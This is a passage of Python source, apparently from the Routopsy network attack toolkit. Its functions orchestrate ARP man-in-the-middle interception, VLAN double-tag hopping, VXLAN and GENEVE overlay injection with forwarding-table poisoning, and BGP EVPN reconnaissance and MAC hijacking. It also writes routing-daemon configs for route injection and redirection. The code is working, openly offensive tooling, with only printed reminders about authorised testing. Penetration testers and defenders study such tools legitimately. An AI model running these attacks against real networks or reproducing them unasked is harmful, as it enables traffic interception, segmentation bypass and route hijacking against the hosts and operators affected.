    L3 attacks produce. Restores the caches and forwarding on the way out.
    """
    from routopsy.protocols import arp

    attacker_mac = utility.get_mac_address_from_interface(interface)
    if not attacker_mac:
        print(Fore.RED + Style.BRIGHT + '[!]Could not read a MAC for {}.'.format(interface))
        sys.exit(1)

    if not gateway_ip:
        gateway_ip = utility.get_default_gateway()
        if not gateway_ip:
            print(Fore.RED + Style.BRIGHT +
                  '[!]No --arp-gateway given and no default gateway found.')
            sys.exit(1)
        print(Fore.YELLOW + Style.BRIGHT + '[-]Using default gateway {}'.format(gateway_ip))

    print(Fore.YELLOW + Style.BRIGHT +
          '[!]ARP MITM silently intercepts another host\'s traffic -- only on '
          'networks you are authorised to test. Caches are restored on exit.')
    print(Fore.YELLOW + Style.BRIGHT + '[-]Resolving MACs for {} and {}...'.format(victim_ip, gateway_ip))
    victim_mac = arp.resolve_mac(victim_ip, interface)
    gateway_mac = arp.resolve_mac(gateway_ip, interface)
    if not victim_mac or not gateway_mac:
        print(Fore.RED + Style.BRIGHT +
              '[!]Could not resolve {}. Are both on this segment?'.format(
                  victim_ip if not victim_mac else gateway_ip))
        sys.exit(1)
    print(Fore.GREEN + Style.BRIGHT + '[+]victim {} @ {} | gateway {} @ {}'.format(
        victim_ip, victim_mac, gateway_ip, gateway_mac))

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Poisoning for {:.0f}s (re-ARP every 2s), forwarding on...'.format(duration))
    utility.set_ipv4_forwarding(True)
    try:
        captured = arp.mitm_and_capture(victim_ip, victim_mac, gateway_ip,
                                        gateway_mac, attacker_mac, interface, duration)
    finally:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Restoring ARP caches and disabling forwarding...')
        arp.restore(victim_ip, victim_mac, gateway_ip, gateway_mac, interface)
        utility.set_ipv4_forwarding(False)

    peers = arp.observe_peers(captured, victim_ip)
    print(Fore.GREEN + Style.BRIGHT +
          '[+]On-path established. Saw the victim converse with {} peer(s):'.format(len(peers)))
    for p in peers:
        print('        {}'.format(p))

    if report_path:
        visibility = report.VisibilityReport(interface, ['arp'], victim_ip)
        pre_cidr, _ = utility.getMainTableIPV4Routes()
        visibility.set_accessible(pre_cidr)
        visibility.add_speaker('arp', victim_ip, False, 'victim @ {}'.format(victim_mac))
        visibility.add_speaker('arp', gateway_ip, False, 'gateway @ {}'.format(gateway_mac))
        visibility.intercept_mode = 'arp-mitm'
        visibility.set_post_attack(['{}/32'.format(victim_ip), '{}/32'.format(gateway_ip)])
        visibility.set_reachable(['{}/32'.format(p) for p in peers])
        report.write_report(visibility, report_path)
        print(Fore.GREEN + Style.BRIGHT + '[+]Wrote network-visibility report to {}'.format(report_path))


def run_vlan_hop(interface, native_vlan, target_vlan, target_ip, src_ip,
                 arp_mac=None, count=5):
    """802.1Q double-tag VLAN hop: inject a payload into a VLAN across a trunk.

    Outer tag = the trunk's native VLAN (popped by the first switch), inner tag =
    the target VLAN (delivered by the far switch). One-way: there is no tagged
    return path, so this injects (an ICMP probe, or a gratuitous ARP to poison a
    cross-VLAN cache) rather than establishing a session.
    """
    from routopsy.protocols import vlan

    src_mac = utility.get_mac_address_from_interface(interface)
    if not src_mac:
        print(Fore.RED + Style.BRIGHT + '[!]Could not read a MAC for {}.'.format(interface))
        sys.exit(1)
    if not src_ip:
        src_ip = utility.get_ip_address_from_interface(interface) or '0.0.0.0'

    print(Fore.YELLOW + Style.BRIGHT +
          '[!]VLAN double-tagging is one-way and breaks segmentation — only on '
          'networks you are authorised to test.')
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Hopping: outer(native) VLAN {} -> inner(target) VLAN {} on {}'.format(
              native_vlan, target_vlan, interface))
    print(Fore.YELLOW + Style.BRIGHT +
          '    Precondition: you must be on the trunk\'s native VLAN ({}) and VLAN '
          '{} must be trunked to the target switch.'.format(native_vlan, target_vlan))

    if arp_mac:
        payload = vlan.gratuitous_arp(src_ip, arp_mac, target_ip)
        kind = 'gratuitous ARP (claim {} is-at {})'.format(src_ip, arp_mac)
    else:
        if not target_ip:
            print(Fore.RED + Style.BRIGHT +
                  '[!]--vlan-target-ip is required for the ICMP probe (or pass '
                  '--vlan-arp-mac to inject a gratuitous ARP instead).')
            sys.exit(1)
        payload = vlan.icmp_probe(src_ip, target_ip)
        kind = 'ICMP echo {} -> {}'.format(src_ip, target_ip)

    print(Fore.YELLOW + Style.BRIGHT + '[-]Injecting {} x {}'.format(count, kind))
    vlan.hop(interface, src_mac, native_vlan, target_vlan, payload, count=count)
    print(Fore.GREEN + Style.BRIGHT +
          '[+]Sent {} double-tagged frame(s) into VLAN {}. One-way: confirm on a '
          'host in the target VLAN (it has no tagged path to reply to you).'.format(
              count, target_vlan))


def run_vxlan_inject(interface, target, vni_spec, overlay, port, reach_ip,
                     poison_mac, listen, timeout):
    """Self-contained VXLAN overlay injection + FDB poisoning.

    Once a VNI is known, the VTEP will decapsulate and bridge anything we send
    for it. This proves an L3 foothold (ICMP echo onto the overlay), optionally
    poisons the victim FDB so overlay traffic floods back to us, and optionally
    sniffs that flooded traffic.
    """
    from routopsy.protocols import vxlan

    try:
        vnis = vxlan.parse_vni_range(vni_spec)
    except ValueError as exc:
        print(Fore.RED + Style.BRIGHT + '[-]Bad --vxlan-vni range: {}'.format(exc))
        sys.exit(1)
    if len(vnis) != 1:
        print(Fore.RED + Style.BRIGHT +
              '[-]--vxlan-inject targets one overlay: give a single --vxlan-vni '
              '(e.g. 5000), not a range.')
        sys.exit(1)
    vni = vnis[0]

    # Pick the overlay source we spoof, and the reach target, from the overlay
    # CIDR when given; reach_ip overrides the target explicitly.
    if overlay:
        targets, overlay_src = vxlan._overlay_probe_targets(overlay)
        default_reach = targets[0]
    else:
        overlay_src = '192.0.2.254'
        default_reach = None
    reach_target = reach_ip or default_reach

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]VXLAN inject against {} VNI {} on udp/{} via {}'.format(
              target, vni, port, interface))
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Spoofing overlay source {}'.format(overlay_src))

    if reach_target:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Testing overlay reachability: ICMP echo -> {}'.format(reach_target))
        res = vxlan.reach_overlay(target, vni, reach_target, overlay_src,
                                  interface, port=port, timeout=timeout)
        if res['reached']:
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]OVERLAY FOOTHOLD CONFIRMED: echo reply from {} ({}) in {} ms'.format(
                      res['reply_src_ip'], res['reply_src_mac'] or '?', res['rtt_ms']))
            if res['target_mac']:
                print('    resolved {} -> {}'.format(reach_target, res['target_mac']))
        else:
            print(Fore.RED + Style.BRIGHT +
                  '[-]No echo reply. The host may be down, not answer ICMP, or the '
                  'VNI/port may be wrong.')
    else:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No reach target (pass --vxlan-reach or --vxlan-overlay) - skipping '
              'the reachability test.')

    if poison_mac:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Poisoning victim FDB: announcing {} as {} on the overlay'.format(
                  poison_mac, overlay_src))
        sent = vxlan.poison_fdb(target, vni, poison_mac, overlay_src, interface,
                                port=port, count=5)
        print(Fore.GREEN + Style.BRIGHT +
              '[+]Sent {} gratuitous ARP frame(s); the VTEP should now tunnel {} '
              'traffic to us.'.format(sent, poison_mac))

    if listen:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Listening {}s for overlay frames flooded to us...'.format(listen))
        seen = vxlan.sniff_overlay(target, interface, port=port, timeout=listen,
                                   vni=vni)
        if not seen:
            print(Fore.YELLOW + Style.BRIGHT + '[-]No overlay frames captured.')
        else:
            print(Fore.GREEN + Style.BRIGHT + '[+]Captured {} overlay frame(s):'.format(len(seen)))
            for rec in seen:
                print('    VNI {} {} -> {}  {}'.format(
                    rec['vni'], rec['eth_src'], rec['eth_dst'], rec['summary']))


def run_vxlan_connect(interface, target, vni_spec, port, local_ip, disconnect):
    """Self-contained kernel-VTEP plumbing for Phase 3 routing follow-through.

    Creates (or with ``disconnect`` removes) a kernel VXLAN netdev joined to the
    victim VNI, giving the host a real interface on the overlay so Routopsy's
    normal --scan/--attack engine can peer a routing protocol over it.
    """
    from routopsy.protocols import vxlan

    try:
        vnis = vxlan.parse_vni_range(vni_spec)
    except ValueError as exc:
        print(Fore.RED + Style.BRIGHT + '[-]Bad --vxlan-vni range: {}'.format(exc))
        sys.exit(1)
    if len(vnis) != 1:
        print(Fore.RED + Style.BRIGHT +
              '[-]--vxlan-connect targets one overlay: give a single --vxlan-vni '
              '(e.g. 5000), not a range.')
        sys.exit(1)
    vni = vnis[0]
    ifname = vxlan.vtep_interface_name(vni)

    if disconnect:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Removing kernel VTEP {}'.format(ifname))
        if vxlan.tear_down_vtep(ifname):
            print(Fore.GREEN + Style.BRIGHT + '[+]Removed {}'.format(ifname))
        else:
            print(Fore.RED + Style.BRIGHT +
                  '[-]Could not remove {} (already gone, or not root?).'.format(ifname))
        return

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Bringing up kernel VTEP {} -> VNI {} via {} (remote {} udp/{})'.format(
              ifname, vni, interface, target, port))
    try:
        vxlan.bring_up_vtep(vni, target, interface, local_ip=local_ip, port=port,
                            name=ifname)
    except Exception as exc:
        print(Fore.RED + Style.BRIGHT +
              '[-]Failed to bring up {}: {}\n'
              '    Needs root (run under sudo) and a bare-metal host -- kernel '
              'VXLAN creation hangs some virtio VMs.'.format(ifname, exc))
        sys.exit(1)

    print(Fore.GREEN + Style.BRIGHT + '[+]{} is up{}'.format(
        ifname, ' with {}'.format(local_ip) if local_ip else ''))
    print(Fore.CYAN + Style.BRIGHT +
          '[+]Now peer a routing protocol over the overlay, e.g.:\n'
          '      sudo -E uv run routopsy --scan --attack '
          '--protocol ospf --interface {} --target <overlay-neighbour> '
          '--inject <prefix>\n'
          '    When done, tear it down:\n'
          '      sudo -E uv run routopsy --vxlan-connect {} '
          '--vxlan-vni {} --vxlan-disconnect'.format(ifname, target, vni))


def run_geneve_scan(interface, target, overlay, vni_spec, ports, timeout):
    """Self-contained GENEVE overlay recon: sweep an endpoint's VNIs and report hits.

    A GENEVE endpoint decapsulates any packet whose VNI it serves without
    checking the outer source IP (VU#199397), so an encapsulated ARP probe that
    draws a re-encapsulated reply both confirms the VNI and leaks overlay
    IP/MACs behind the tunnel.
    """
    from routopsy.protocols import geneve

    try:
        vnis = geneve.parse_vni_range(vni_spec)
    except ValueError as exc:
        print(Fore.RED + Style.BRIGHT + '[-]Bad --geneve-vni range: {}'.format(exc))
        sys.exit(1)

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]GENEVE recon against {} - {} VNI(s) on port(s) {} via {}'.format(
              target, len(vnis), ','.join(str(p) for p in ports), interface))
    if overlay:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Probing overlay subnet {}'.format(overlay))
    else:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No --geneve-overlay given; replies are less likely without a '
              'real overlay target to ARP for.')

    def _progress(vni, port, hits):
        if hits:
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]VNI {} LIVE on udp/{}'.format(vni, port))

    results = geneve.scan(target, vnis, overlay, interface, ports=ports,
                          timeout=timeout, progress=_progress)

    if not results:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No VNIs responded. The endpoint may serve a different range, use '
              'a different port, or filter the probe source.')
        return

    print(Fore.GREEN + Style.BRIGHT + '\n[+]Discovered {} live VNI(s):'.format(len(results)))
    for vni in sorted(results):
        hits = results[vni]
        print(Fore.GREEN + Style.BRIGHT + '    VNI {}:'.format(vni))
        overlay_hosts = sorted({(h['inner_src_ip'], h['inner_src_mac'])
                                for h in hits if h['inner_src_ip']})
        if overlay_hosts:
            for ip_addr, mac in overlay_hosts:
                print('        overlay host {} ({})'.format(ip_addr, mac))
        else:
            print('        (confirmed live; no overlay host IP/MAC leaked in the reply)')


def run_geneve_inject(interface, target, vni_spec, overlay, port, reach_ip,
                      poison_mac, listen, timeout):
    """Self-contained GENEVE overlay injection + FDB poisoning.

    Once a VNI is known, the endpoint will decapsulate and bridge anything we
    send for it. This proves an L3 foothold (ICMP echo onto the overlay),
    optionally poisons the victim FDB so overlay traffic floods back to us, and
    optionally sniffs that flooded traffic.
    """
    from routopsy.protocols import geneve

    try:
        vnis = geneve.parse_vni_range(vni_spec)
    except ValueError as exc:
        print(Fore.RED + Style.BRIGHT + '[-]Bad --geneve-vni range: {}'.format(exc))
        sys.exit(1)
    if len(vnis) != 1:
        print(Fore.RED + Style.BRIGHT +
              '[-]--geneve-inject targets one overlay: give a single --geneve-vni '
              '(e.g. 5000), not a range.')
        sys.exit(1)
    vni = vnis[0]

    if overlay:
        targets, overlay_src = geneve._overlay_probe_targets(overlay)
        default_reach = targets[0]
    else:
        overlay_src = '192.0.2.254'
        default_reach = None
    reach_target = reach_ip or default_reach

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]GENEVE inject against {} VNI {} on udp/{} via {}'.format(
              target, vni, port, interface))
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Spoofing overlay source {}'.format(overlay_src))

    if reach_target:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Testing overlay reachability: ICMP echo -> {}'.format(reach_target))
        res = geneve.reach_overlay(target, vni, reach_target, overlay_src,
                                   interface, port=port, timeout=timeout)
        if res['reached']:
            print(Fore.GREEN + Style.BRIGHT +
                  '[+]OVERLAY FOOTHOLD CONFIRMED: echo reply from {} ({}) in {} ms'.format(
                      res['reply_src_ip'], res['reply_src_mac'] or '?', res['rtt_ms']))
            if res['target_mac']:
                print('    resolved {} -> {}'.format(reach_target, res['target_mac']))
        else:
            print(Fore.RED + Style.BRIGHT +
                  '[-]No echo reply. The host may be down, not answer ICMP, or the '
                  'VNI/port may be wrong.')
    else:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]No reach target (pass --geneve-reach or --geneve-overlay) - '
              'skipping the reachability test.')

    if poison_mac:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Poisoning victim FDB: announcing {} as {} on the overlay'.format(
                  poison_mac, overlay_src))
        sent = geneve.poison_fdb(target, vni, poison_mac, overlay_src, interface,
                                 port=port, count=5)
        print(Fore.GREEN + Style.BRIGHT +
              '[+]Sent {} gratuitous ARP frame(s); the endpoint should now tunnel '
              '{} traffic to us.'.format(sent, poison_mac))

    if listen:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Listening {}s for overlay frames flooded to us...'.format(listen))
        seen = geneve.sniff_overlay(target, interface, port=port, timeout=listen,
                                    vni=vni)
        if not seen:
            print(Fore.YELLOW + Style.BRIGHT + '[-]No overlay frames captured.')
        else:
            print(Fore.GREEN + Style.BRIGHT + '[+]Captured {} overlay frame(s):'.format(len(seen)))
            for rec in seen:
                print('    VNI {} {} -> {}  {}'.format(
                    rec['vni'], rec['eth_src'], rec['eth_dst'], rec['summary']))


def run_geneve_connect(interface, target, vni_spec, port, local_ip, disconnect):
    """Self-contained kernel-GENEVE plumbing for Phase 3 routing follow-through.

    Creates (or with ``disconnect`` removes) a kernel GENEVE netdev joined to the
    victim VNI, giving the host a real interface on the overlay so Routopsy's
    normal --scan/--attack engine can peer a routing protocol over it.
    """
    from routopsy.protocols import geneve

    try:
        vnis = geneve.parse_vni_range(vni_spec)
    except ValueError as exc:
        print(Fore.RED + Style.BRIGHT + '[-]Bad --geneve-vni range: {}'.format(exc))
        sys.exit(1)
    if len(vnis) != 1:
        print(Fore.RED + Style.BRIGHT +
              '[-]--geneve-connect targets one overlay: give a single --geneve-vni '
              '(e.g. 5000), not a range.')
        sys.exit(1)
    vni = vnis[0]
    ifname = geneve.geneve_interface_name(vni)

    if disconnect:
        print(Fore.YELLOW + Style.BRIGHT + '[-]Removing kernel GENEVE netdev {}'.format(ifname))
        if geneve.tear_down_geneve(ifname):
            print(Fore.GREEN + Style.BRIGHT + '[+]Removed {}'.format(ifname))
        else:
            print(Fore.RED + Style.BRIGHT +
                  '[-]Could not remove {} (already gone, or not root?).'.format(ifname))
        return

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Bringing up kernel GENEVE {} -> VNI {} (remote {} udp/{})'.format(
              ifname, vni, target, port))
    try:
        geneve.bring_up_geneve(vni, target, local_ip=local_ip, port=port,
                               name=ifname)
    except Exception as exc:
        print(Fore.RED + Style.BRIGHT +
              '[-]Failed to bring up {}: {}\n'
              '    Needs root (run under sudo) and a bare-metal host -- kernel '
              'tunnel creation hangs some virtio VMs.'.format(ifname, exc))
        sys.exit(1)

    print(Fore.GREEN + Style.BRIGHT + '[+]{} is up{}'.format(
        ifname, ' with {}'.format(local_ip) if local_ip else ''))
    print(Fore.CYAN + Style.BRIGHT +
          '[+]Now peer a routing protocol over the overlay, e.g.:\n'
          '      sudo -E uv run routopsy --scan --attack '
          '--protocol ospf --interface {} --target <overlay-neighbour> '
          '--inject <prefix>\n'
          '    When done, tear it down:\n'
          '      sudo -E uv run routopsy --geneve-connect {} '
          '--geneve-vni {} --geneve-disconnect'.format(ifname, target, vni))


def run_evpn_scan(peer, local_as, local_ip, router_id, timeout):
    """Self-contained BGP EVPN recon: peer a fabric (receive-only) and map the overlay.

    VXLAN's EVPN control plane (RFC 7432) advertises MAC/IP reachability over
    MP-BGP. Peering it -- at a route-reflector or an accepting leaf -- and
    listening hands you the whole overlay: Type-2 (MAC/IP) routes reveal each
    host MAC, its IP, its VNI and the VTEP behind it; Type-3 (IMET) routes
    enumerate the VTEPs. Advertises nothing; this is the recon a Type-2 MAC
    hijack builds on.
    """
    from routopsy.protocols import evpn

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]EVPN recon: peering {} as AS {} (router-id {}), listening {:.0f}s'.format(
              peer, local_as, router_id or local_ip or '0.0.0.1', timeout))
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Receive-only: Routopsy advertises no routes.')

    def _progress(kind, obj):
        if kind == 'established':
            print(Fore.GREEN + Style.BRIGHT + '[+]EVPN session established')

    try:
        result = evpn.scan(peer, local_as, local_ip, router_id=router_id,
                           listen=timeout, progress=_progress)
    except OSError as exc:
        print(Fore.RED + Style.BRIGHT +
              '[-]Could not peer {}: {}'.format(peer, exc))
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]The target must accept a BGP session from you (reachable TCP/179, '
              'matching AS, and an RR/leaf configured to peer). This is the same '
              'unauthenticated-adjacency premise as the DRP attacks.')
        return

    if not result['established']:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Session did not establish (no KEEPALIVE seen). Check the AS '
              '(--evpn-asn), source address (--evpn-local-ip) and that the peer '
              'accepts the session.')
        return

    overlay = result['overlay']
    if not overlay['vteps'] and not overlay['macs']:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Peered, but no EVPN routes received in the window. The fabric may '
              'be idle, or the peer did not reflect routes to us (not an RR client).')
        return

    print(Fore.GREEN + Style.BRIGHT + '\n[+]Overlay map:')
    print(Fore.GREEN + Style.BRIGHT + '[+]VNIs: {}'.format(
        ', '.join(str(v) for v in overlay['vnis']) or '(none)'))
    print(Fore.GREEN + Style.BRIGHT + '[+]VTEPs: {}'.format(
        ', '.join(overlay['vteps']) or '(none)'))
    if overlay['imet']:
        print(Fore.GREEN + Style.BRIGHT + '[+]VTEPs advertising multicast (Type-3):')
        for e in overlay['imet']:
            print('    {}  rd {}'.format(e['vtep'], e['rd']))
    if overlay['macs']:
        print(Fore.GREEN + Style.BRIGHT + '[+]Hosts learned (Type-2 MAC/IP):')
        for m in overlay['macs']:
            print('    {}  ip {:<24}  vni {}  behind VTEP {}  (rd {})'.format(
                m['mac'], m['ip'] or '-', m['vni'], m['vtep'], m['rd']))
    print(Fore.YELLOW + Style.BRIGHT +
          '\n[-]Each host MAC above can be hijacked by advertising a Type-2 route '
          'for it pointing at your own VTEP.')


def run_evpn_hijack(peer, local_as, local_ip, victim_mac, attacker_vtep, vni,
                    victim_ip, router_id, rd, mobility_seq, sticky,
                    announce_vtep, duration):
    """Type-2 MAC hijack: advertise a victim MAC as living behind our VTEP.

    Peers the fabric's BGP EVPN (an RR or an accepting leaf) and originates a
    Type-2 (MAC/IP Advertisement) route claiming ``victim_mac`` sits behind
    ``attacker_vtep`` on ``vni``. Carrying the VNI's auto Route Target (so leaves
    import it), the VXLAN encapsulation community and a MAC Mobility sequence
    that out-ranks the genuine route, every VTEP re-installs ``victim_mac ->
    attacker`` and unicast for that MAC is tunnelled to us. Holds the session so
    the route stays; dropping it withdraws the lie.
    """
    from routopsy.protocols import evpn

    print(Fore.YELLOW + Style.BRIGHT +
          '[-]EVPN hijack: peering {} as AS {} (router-id {})'.format(
              peer, local_as, router_id or local_ip or attacker_vtep))
    print(Fore.YELLOW + Style.BRIGHT +
          '[-]Advertising {} as behind VTEP {} on VNI {} '
          '(mobility seq {}{})'.format(
              victim_mac, attacker_vtep, vni, mobility_seq,
              ', sticky' if sticky else ''))

    def _progress(kind, obj):
        if kind == 'established':
            print(Fore.GREEN + Style.BRIGHT + '[+]EVPN session established')
        elif kind == 'advertised':
            print(Fore.RED + Style.BRIGHT +
                  '[+]Injected {} UPDATE(s): {} now points at {}'.format(
                      obj, victim_mac, attacker_vtep))
            print(Fore.YELLOW + Style.BRIGHT +
                  '[-]Holding the session open to keep the route installed. '
                  'Ctrl-C (or the window elapsing) withdraws it.')
        elif kind == 'observed':
            k, nh, r = obj
            if r.get('route_type') == evpn.EVPN_RT_MAC_IP and \
                    r.get('mac') == victim_mac and nh and nh != attacker_vtep:
                print(Fore.YELLOW + Style.BRIGHT +
                      '[-]Real VTEP {} is still advertising {} (MAC-mobility '
                      'contest in progress)'.format(nh, victim_mac))
        elif kind == 'notification':
            print(Fore.RED + Style.BRIGHT +
                  '[-]Peer sent NOTIFICATION (session torn down): {}'.format(obj))

    try:
        result = evpn.hijack(
            peer, local_as, local_ip, victim_mac, attacker_vtep, vni,
            rd=rd, victim_ip=victim_ip, router_id=router_id,
            mobility_seq=mobility_seq, sticky=sticky,
            announce_vtep=announce_vtep, duration=duration, progress=_progress)
    except OSError as exc:
        print(Fore.RED + Style.BRIGHT +
              '[-]Could not peer {}: {}'.format(peer, exc))
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]The target must accept a BGP session from you (reachable '
              'TCP/179, matching AS, an RR/leaf configured to peer). Same '
              'unauthenticated-adjacency premise as the DRP attacks.')
        return

    if not result['established']:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Session did not establish (no KEEPALIVE). Check --evpn-asn, '
              '--evpn-local-ip and that the peer accepts the session.')
        return
    if not result['advertised']:
        print(Fore.YELLOW + Style.BRIGHT +
              '[-]Session came up but the window closed before the route was '
              'injected; raise --evpn-hold-time.')
        return
    print(Fore.GREEN + Style.BRIGHT +
          '[+]Hijack window elapsed; route withdrawn as the session closed.')


def _collect_speakers(visibility):
    """Populate the report's discovered-speaker list from the scan results."""
    for p in vulnerable_ospf_packets:
        visibility.add_speaker('ospf', p.source_ip, getattr(p, 'authtype', 0) == 2,
                               'area {}'.format(p.area_id))
    for p in vulnerable_rip_packets:
        visibility.add_speaker('rip', p.source_ip, bool(getattr(p, 'authentication_type', None)),
                               'RIPv{}'.format(p.version or 2))
    for p in vulnerable_eigrp_packets:
        visibility.add_speaker('eigrp', p.source_ip, False, 'AS {}'.format(p.asn))
    for p in vulnerable_isis_packets:
        visibility.add_speaker('isis', p.source_ip, getattr(p, 'authtype', 0) not in (None, 0),
                               'system-id {}, L{}, area {}'.format(p.system_id, p.level, p.area))
    for p in vulnerable_bgp_packets:
        detail = 'AS {}, router-id {}'.format(p.local_as, p.bgp_id)
        likely_cni, reason = bgp.classify_bgp_speaker(p.local_as)
        if likely_cni:
            detail += ' — likely Kubernetes/CNI node ({})'.format(reason)
        visibility.add_speaker('bgp', p.source_ip, False, detail)
    for p in vulnerable_hsrp_packets:
        visibility.add_speaker('hsrp', p.source_ip, bool(getattr(p, 'authentication', None)),
                               'group {}, vIP {}'.format(p.group, p.virtual_ip))
    for p in vulnerable_vrrp_packets:
        visibility.add_speaker('vrrp', p.source_ip,
                               getattr(p, 'authentication_type', 0) not in (None, 0),
                               'VRID {}, vIP {}'.format(p.virtual_router_id, p.virtual_ip_address))
    for p in vulnerable_glbp_packets:
        visibility.add_speaker('glbp', p.source_ip,
                               getattr(p, 'authentication', None) == '<md5>',
                               'group {}, vIP {}'.format(p.group, p.virtual_ip))


def _finalise_report_attack_state(visibility, converge_timeout=60, poll_interval=5):
    """Capture reachable (learned) routes + the prefixes now pulled to us.

    The weaponised router needs time to form adjacencies and run SPF before it
    has learned any routes, so poll ``show ip route`` until it reports learned
    prefixes (or we give up) rather than relying on a single fixed sleep.
    """
    learned = []
    deadline = time.time() + converge_timeout
    while True:
        raw = docker_wrapper.get_learned_routes()
        if raw:
            learned = report.parse_frr_routes(raw)
        if learned or time.time() >= deadline:
            break
        time.sleep(poll_interval)
    if learned:
        visibility.set_reachable(learned)
    if user_var.inject:
        visibility.intercept_mode = 'inject'
        visibility.set_post_attack(user_var.ipaddress or [])
    elif user_var.redirect:
        visibility.intercept_mode = 'redirect'
        visibility.set_post_attack(user_var.redirectaddresses or [])
    elif user_var.inject_local:
        visibility.intercept_mode = 'inject-local'
        visibility.set_post_attack(user_var.inject_local_ip_addresses or [])
    elif user_var.redirect_local:
        visibility.intercept_mode = 'redirect-local'
        visibility.set_post_attack(user_var.redirect_local_ip_addresses or [])


def main():

    # cidr, gateway = utility.getMainTableIPV4Routes()

    if user_var.clean:
        docker_wrapper.stop_and_remove_containers()
        if 'vrrp' in user_var.protocol:
            pass

        if 'ospf' in user_var.protocol or 'rip' in user_var.protocol or 'eigrp' in user_var.protocol or 'bgp' in user_var.protocol or 'isis' in user_var.protocol:
            if user_var.redirect or user_var.redirect_local:
                utility.iptablesFILTER("del", user_var)
                utility.iptablesDNAT("del", user_var)
                utility.iptablesSNAT("del", user_var)
                # if user_var.inject:
                #     utility.deleteRoutes(redirect)
            else:
                utility.iptablesFILTER("del", user_var)
                utility.iptablesSNAT("del", user_var)
                # utility.deleteRoutes(ipaddresses)

            # restore host forwarding to its default (off)
            utility.set_ipv4_forwarding(False)

            # FIXME THIS IS A BAD WAY TO DO IT
            # netwithcidr, gateway = utility.getMainTableIPV4Routes()

            # cidr2, gateway2 = utility.getMainTableIPV4Routes()

            # list_of_differences = utility.compare_routing_tables(cidr, gateway, cidr2, gateway2)
            # utility.editRoutes(netwithcidr, gateway, "delete")

            # FIXME Put this stuff in /dev/shm or /tmp
            original_cidr_list = pickle.load(open('{}/cidr.p'.format(user_var.path), 'rb'))
            original_gateway_list = pickle.load(open('{}/gws.p'.format(user_var.path), 'rb'))
            current_cidr_list, current_gateway_list = utility.getMainTableIPV4Routes()

            list_of_differences = utility.compare_routing_tables(original_cidr_list, original_gateway_list, \
                                                                current_cidr_list, current_gateway_list)

            cidr_differences = []
            gateway_differences = []

            for x in list_of_differences[1]:
                cidr_differences.append(x[0])
                gateway_differences.append(x[1])

            utility.editRoutes(cidr_differences, gateway_differences, "delete")

    elif user_var.scan:
        # Snapshot what the attacker can already reach, before touching anything,
        # so the report can show what the attack newly exposed.
        visibility = None
        if getattr(user_var, 'report', None):
            visibility = report.VisibilityReport(user_var.interface, user_var.protocol, user_var.target)
            pre_cidr, _ = utility.getMainTableIPV4Routes()
            visibility.set_accessible(pre_cidr)

        print(Fore.YELLOW + Style.BRIGHT + '[-]Performing a scan on the following protocols: {}'.format(user_var.protocol))
        if vuln_scanner.start_scan():
            if visibility is not None:
                _collect_speakers(visibility)
            if 'ospf' in user_var.protocol or 'rip' in user_var.protocol or 'eigrp' in user_var.protocol or 'bgp' in user_var.protocol or 'isis' in user_var.protocol:
                if not os.path.exists(user_var.path):
                    print(Fore.YELLOW + Style.BRIGHT + "[-]Provided path does not exist.")
                    try:
                        os.mkdir(user_var.path)
                    except OSError:
                        print("Creation of the path {} failed. Could not create configuration files.".format(user_var.path))
                        return

                try:
                    copyfile(_DAEMONS_FILE, '{}/daemons'.format(user_var.path))
                    print(Fore.YELLOW + Style.BRIGHT + '[-]Copied daemons file to {}'.format(user_var.path))
                except Exception:
                    print('Could not copy over daemons, please look at {}'.format(user_var.path))
                    return

                for v_packet in vulnerable_eigrp_packets:
                    eigrp_config, staticd_config, pbrd_config = eigrp.build_configurations(v_packet)
                    writer = open('{}/{}_eigrpd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(eigrp_config)
                    writer.close()
                    writer = open('{}/{}_staticd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(staticd_config)
                    writer.close()
                    writer = open('{}/{}_pbrd.conf'.format(user_var.path,v_packet.source_ip), 'w')
                    writer.write(pbrd_config)
                    writer.close()
                    
                    print(Fore.CYAN + Style.BRIGHT + '[+]Created EIGRP configurations for {} in {}'.format(v_packet.source_ip, user_var.path))

                for v_packet in vulnerable_ospf_packets:
                    ospfd_config, staticd_config, pbrd_config = ospf.build_configurations(v_packet)
                    
                    writer = open('{}/{}_ospfd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(ospfd_config)
                    writer.close()
                    writer = open('{}/{}_staticd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(staticd_config)
                    writer.close()
                    writer = open('{}/{}_pbrd.conf'.format(user_var.path, v_packet.source_ip), 'w')
                    writer.write(pbrd_config)
                    writer.close()

                    # FIXME
                    # Code for demo, to come back to this and give it a proper cleaning
                    if user_var.redirect_local or user_var.inject_local:
                        ospfd_peer_config, staticd_peer_config = ospf.build_peer_configuration(v_packet)
                        writer = open('{}/{}_peer_ospfd.conf'.format(user_var.path, v_packet.source_ip), 'w')
